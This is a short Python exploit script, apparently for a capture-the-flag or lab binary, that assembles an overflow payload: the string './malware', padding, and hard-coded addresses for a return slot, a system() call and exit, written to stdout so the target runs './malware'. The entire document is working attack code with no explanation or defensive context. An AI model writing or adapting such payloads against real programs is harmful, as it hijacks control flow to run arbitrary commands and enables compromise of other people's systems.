import struct
import sys


def p64(value):
    return struct.pack("<Q", value)


CMD_BUF = 0x6030D0          
SYSTEM_CALL = 0x401A6B      
EXIT_PLT = 0x401880         
RET_SLOT = 0x721000800FE8   

payload = b"./malware\x00"  
payload += b"A" * 6         
payload += p64(RET_SLOT)    
payload += p64(SYSTEM_CALL) 
payload += p64(EXIT_PLT)    
payload += b"\n"            

sys.stdout.buffer.write(payload)
